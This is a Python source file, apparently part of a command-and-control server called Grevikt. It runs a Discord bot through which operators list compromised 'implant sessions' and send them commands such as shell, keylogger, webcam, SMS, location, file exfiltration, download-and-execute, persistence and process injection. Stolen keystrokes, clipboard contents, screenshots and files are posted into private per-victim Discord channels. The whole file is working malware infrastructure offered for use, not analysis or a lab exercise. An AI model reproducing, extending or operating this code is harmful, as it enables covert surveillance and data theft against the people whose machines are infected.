import asyncio
import io
import logging
import os
import time

import discord
from discord import app_commands

log = logging.getLogger("grevikt.relay.discord")

from ..secrets import get_secret
BOT_TOKEN = get_secret("DISCORD_RELAY_BOT_TOKEN")
_DEFAULT_GUILD_ID = int(os.environ.get("DISCORD_RELAY_GUILD_ID", "0"))

TAG_TO_CHANNEL = {
    "SCREENSHOT":    "screenshots",
    "WEBCAM":        "screenshots",
    "CLIPBOARD_IMG": "screenshots",
    "CAMERA":        "screenshots",
    "KEYLOG":        "text-data",
    "CLIPBOARD":     "text-data",
    "RECON":         "text-data",
    "AUDIO":         "files",
    "FILE":          "files",
    "SMS":           "text-data",
    "LOCATION":      "text-data",
    "DEBUG":         "general",
    "IDENT":         "general",
    "SHELL":         "text-data",
}

CHANNEL_NAMES = ["general", "screenshots", "text-data", "files"]

MAX_MSG_LEN = 1900
MAX_FILE_SIZE = 8 * 1024 * 1024

VALID_COMMANDS = {
    "recon", "shell", "screenshot", "webcam", "camera", "keylogger",
    "clipboard", "audio", "file_exfil", "sms", "location",
    "download_exec", "persistence", "remote_desktop",
    "process_inject", "toast", "selfdestruct",
}


class DiscordRelay:
    def __init__(self):
        self.ready = False
        self.bot: discord.Client | None = None
        self._task: asyncio.Task | None = None
        self._session_categories: dict[str, dict[str, int]] = {}
        self._tree: app_commands.CommandTree | None = None

    async def start(self):
        if not BOT_TOKEN:
            print("[!] Discord relay disabled (no DISCORD_RELAY_BOT_TOKEN)")
            return

        intents = discord.Intents.default()
        intents.guilds = True
        intents.message_content = True
        self.bot = discord.Client(intents=intents)
        self._tree = app_commands.CommandTree(self.bot)
        self._register_commands()

        @self.bot.event
        async def on_ready():
            self.ready = True
            if _DEFAULT_GUILD_ID:
                guild = discord.Object(id=_DEFAULT_GUILD_ID)
                self._tree.copy_global_to(guild=guild)
                await self._tree.sync(guild=guild)
            print(f"[+] Discord relay bot connected as {self.bot.user}")

        @self.bot.event
        async def on_interaction(interaction: discord.Interaction):
            if interaction.type == discord.InteractionType.application_command:
                await self._tree._call(interaction)

        @self.bot.event
        async def on_message(message):
            if message.author.bot:
                return
            await self._handle_channel_command(message)

        self._task = asyncio.create_task(self._run())
        print("[+] Discord relay bot starting...")

    def _register_commands(self):
        tree = self._tree

        @tree.command(name="sessions", description="List active implant sessions")
        async def cmd_sessions(interaction: discord.Interaction):
            from ..state import shell_sessions
            if not shell_sessions:
                await interaction.response.send_message("No active sessions.", ephemeral=True)
                return
            lines = []
            for sid, s in shell_sessions.items():
                via = getattr(s, "via", "shell")
                age = int(time.time() - s.connected_at)
                mins = age // 60
                lines.append(f"`{sid}` | {s.addr} | {via} | {mins}m ago")
            msg = "**Active Sessions**\n" + "\n".join(lines[:20])
            if len(shell_sessions) > 20:
                msg += f"\n*...and {len(shell_sessions) - 20} more*"
            await interaction.response.send_message(msg, ephemeral=True)

        @tree.command(name="cmd", description="Send a command to a session")
        @app_commands.describe(
            session="Session ID (or partial match)",
            command="Command name (recon, shell, screenshot, etc.)",
            arg="Optional argument",
        )
        async def cmd_send(interaction: discord.Interaction, session: str, command: str, arg: str = ""):
            result = await self._send_session_command(session, command, arg)
            await interaction.response.send_message(result, ephemeral=True)

        @tree.command(name="cleanup", description="Delete your stale session categories")
        async def cmd_cleanup(interaction: discord.Interaction):
            await interaction.response.defer(ephemeral=True)
            count = await self._cleanup_categories(interaction.user.id)
            await interaction.followup.send(f"Cleaned up {count} of your stale session categor{'y' if count == 1 else 'ies'}.", ephemeral=True)

        @tree.command(name="kill", description="Close a session")
        @app_commands.describe(session="Session ID (or partial match)")
        async def cmd_kill(interaction: discord.Interaction, session: str):
            from ..state import shell_sessions, close_session
            sid = self._resolve_session(session)
            if not sid:
                await interaction.response.send_message(f"Session `{session}` not found.", ephemeral=True)
                return
            await close_session(sid)
            await interaction.response.send_message(f"Session `{sid}` closed.", ephemeral=True)

        @tree.command(name="help", description="Show available commands")
        async def cmd_help(interaction: discord.Interaction):
            msg = (
                "**Grevikt Bot Commands**\n"
                "`/sessions` — List active sessions\n"
                "`/cmd <session> <command> [arg]` — Send command to session\n"
                "`/kill <session>` — Close a session\n"
                "`/cleanup` — Delete stale Discord categories\n"
                "`/help` — This message\n\n"
                "**In session channels**, type a command directly:\n"
                "`recon` `screenshot` `webcam` `shell` `keylogger` "
                "`clipboard` `audio` `sms` `location` "
                "`file_exfil` `selfdestruct`\n"
                "Or with args: `audio 30` `file_exfil /sdcard/DCIM`"
            )
            await interaction.response.send_message(msg, ephemeral=True)

    async def _handle_channel_command(self, message: discord.Message):
        """Handle plain messages in session channels as commands."""
        if not message.guild:
            return
        channel = message.channel
        if not isinstance(channel, discord.TextChannel) or not channel.category:
            return

        cat_name = channel.category.name
        session_id = self._category_to_session(cat_name)
        if not session_id:
            return

        text = message.content.strip()
        if not text:
            return

        parts = text.split(None, 1)
        cmd = parts[0].lower()
        arg = parts[1] if len(parts) > 1 else ""

        if cmd not in VALID_COMMANDS:
            return

        result = await self._send_session_command(session_id, cmd, arg)
        await message.reply(result, mention_author=False)

    def _category_to_session(self, cat_name: str) -> str | None:
        """Try to find an active session matching a category name."""
        from ..state import shell_sessions
        for sid in shell_sessions:
            if self._make_category_name(sid) == cat_name:
                return sid
        return None

    def _resolve_session(self, query: str) -> str | None:
        from ..state import shell_sessions
        if query in shell_sessions:
            return query
        for sid in shell_sessions:
            if query in sid:
                return sid
        return None

    async def _send_session_command(self, session_query: str, cmd: str, arg: str = "") -> str:
        from ..state import (
            shell_sessions, http_sessions_rev, http_pending_cmds,
            http_shell_inputs, http_shell_outputs, broadcast_live,
        )

        cmd = cmd.strip().lower()
        if cmd not in VALID_COMMANDS:
            return f"Unknown command `{cmd}`. Valid: {', '.join(sorted(VALID_COMMANDS))}"

        sid = self._resolve_session(session_query)
        if not sid:
            return f"Session `{session_query}` not found."

        session = shell_sessions.get(sid)
        if not session:
            return f"Session `{sid}` no longer active."

        cmd_str = f"{cmd}:{arg}" if arg else cmd
        via = getattr(session, "via", "shell")

        try:
            if via == "http":
                http_sid = http_sessions_rev.get(sid)
                if http_sid:
                    prev = http_pending_cmds.get(http_sid, "")
                    http_pending_cmds[http_sid] = (prev + "\n" + cmd_str).strip() if prev else cmd_str
                    if cmd == "shell":
                        http_shell_inputs.setdefault(http_sid, [])
                        http_shell_outputs.setdefault(http_sid, asyncio.Queue())
                        await broadcast_live({"type": "shell_ready", "id": sid, "addr": session.addr})
                else:
                    return f"HTTP session `{sid}` has no mapped implant SID."
            elif via == "exfil":
                payload = f"<<<CMD:{cmd_str}>>>\n".encode()
                session.writer.write(payload)
                await session.writer.drain()
            else:
                payload = f"\x01C2:{cmd_str}\n".encode()
                session.writer.write(payload)
                await session.writer.drain()
        except (ConnectionResetError, BrokenPipeError, OSError) as e:
            return f"Session `{sid}` connection lost: {e}"

        return f"Sent `{cmd_str}` to `{sid}` (via {via})"

    async def _cleanup_categories(self, caller_id: int, guild_id: int = 0) -> int:
        from ..state import shell_sessions
        gid = guild_id or _DEFAULT_GUILD_ID
        if not gid:
            return 0
        guild = self.bot.get_guild(gid)
        if not guild:
            return 0

        active_cat_names = set()
        for sid in shell_sessions:
            active_cat_names.add(self._make_category_name(sid))

        deleted = 0
        for cat in list(guild.categories):
            has_session_channels = all(
                ch.name in CHANNEL_NAMES for ch in cat.channels
            ) and len(cat.channels) > 0

            if not has_session_channels or cat.name in active_cat_names:
                continue

            caller_owns = any(
                target.id == caller_id
                for target in cat.overwrites
                if not isinstance(target, discord.Role)
            )
            if not caller_owns:
                continue

            try:
                for ch in cat.channels:
                    await ch.delete()
                await cat.delete()
                deleted += 1
            except Exception as e:
                log.error(f"Failed to delete category {cat.name}: {e}")

        self._session_categories = {
            k: v for k, v in self._session_categories.items()
            if any(self._make_category_name(sid) in k for sid in shell_sessions)
        }
        return deleted

    async def _run(self):
        try:
            await self.bot.start(BOT_TOKEN)
        except Exception as e:
            log.error(f"Discord relay bot failed: {e}")
            self.ready = False

    async def stop(self):
        if self.bot and not self.bot.is_closed():
            await self.bot.close()
        if self._task:
            self._task.cancel()
            try:
                await self._task
            except (asyncio.CancelledError, Exception):
                pass
        self.ready = False

    def _make_category_name(self, session_label: str) -> str:
        if not session_label:
            return "unknown-session"
        parts = session_label.split("_", 2)
        if len(parts) >= 3:
            ip, hostname, username = parts[0], parts[1], parts[2]
            return f"{hostname}-{username}-{ip}"[:95]
        return session_label[:95]

    async def _get_or_create_session_category(self, conf: dict, session_label: str) -> dict[str, int]:
        cache_key = f"{conf.get('username', '')}:{session_label}"
        if cache_key in self._session_categories:
            return self._session_categories[cache_key]

        gid = int(conf.get("guild_id") or _DEFAULT_GUILD_ID or 0)
        if not gid:
            log.warning("Discord relay: no guild_id configured for this user")
            return {}

        guild = self.bot.get_guild(gid)
        if not guild:
            try:
                guild = await self.bot.fetch_guild(gid)
            except Exception:
                log.warning(f"Discord relay: bot is not in guild {gid} — operator must add it first")
                return {}

        cat_name = self._make_category_name(session_label)

        for cat in guild.categories:
            if cat.name == cat_name:
                channels = {ch.name: ch.id for ch in cat.channels}
                self._session_categories[cache_key] = channels
                return channels

        category = await guild.create_category(
            cat_name,
            overwrites={
                guild.default_role: discord.PermissionOverwrite(read_messages=False),
                guild.me: discord.PermissionOverwrite(
                    read_messages=True, send_messages=True,
                    manage_channels=True, attach_files=True),
            }
        )

        member_id = conf.get("discord_member_id")
        if member_id:
            try:
                member = await guild.fetch_member(int(member_id))
                await category.set_permissions(member,
                    read_messages=True, send_messages=True, attach_files=True)
            except Exception:
                pass

        channels = {}
        for name in CHANNEL_NAMES:
            ch = await category.create_text_channel(name)
            channels[name] = ch.id

        self._session_categories[cache_key] = channels
        return channels

    def _pick_channel(self, channels: dict[str, int], tag: str) -> int | None:
        name = TAG_TO_CHANNEL.get(tag, "general")
        return channels.get(name) or channels.get("general")

    async def send_exfil(self, conf: dict, tag: str, filename: str,
                         data: bytes, session_label: str, orig_path: str):
        try:
            channels = await self._get_or_create_session_category(conf, session_label)
            if not channels:
                return

            ch_id = self._pick_channel(channels, tag)
            if not ch_id:
                return

            channel = self.bot.get_channel(ch_id)
            if not channel:
                try:
                    channel = await self.bot.fetch_channel(ch_id)
                except Exception:
                    return

            header = f"**{tag}**"
            if orig_path:
                header += f"\n`{orig_path}`"

            is_text = tag in ("KEYLOG", "CLIPBOARD", "RECON", "SMS", "LOCATION",
                              "DEBUG", "SHELL")

            if is_text and len(data) < MAX_MSG_LEN:
                text = data.decode("utf-8", errors="replace")
                await channel.send(f"{header}\n```\n{text[:MAX_MSG_LEN]}\n```")
            elif len(data) <= MAX_FILE_SIZE:
                f = discord.File(io.BytesIO(data), filename=filename)
                await channel.send(header, file=f)
            else:
                await channel.send(f"{header}\n*File too large ({len(data)} bytes) — view on dashboard*")

        except Exception as e:
            log.error(f"Discord relay error: {e}")

    async def send_session_alert(self, conf: dict, session_id: str, addr: str):
        try:
            channels = await self._get_or_create_session_category(conf, session_id)
            if not channels:
                return

            ch_id = channels.get("general")
            if not ch_id:
                return

            channel = self.bot.get_channel(ch_id)
            if not channel:
                try:
                    channel = await self.bot.fetch_channel(ch_id)
                except Exception:
                    return

            await channel.send(
                f"**New session connected**\nIP: `{addr}`\nTime: <t:{int(time.time())}:F>"
            )
        except Exception as e:
            log.error(f"Discord session alert error: {e}")
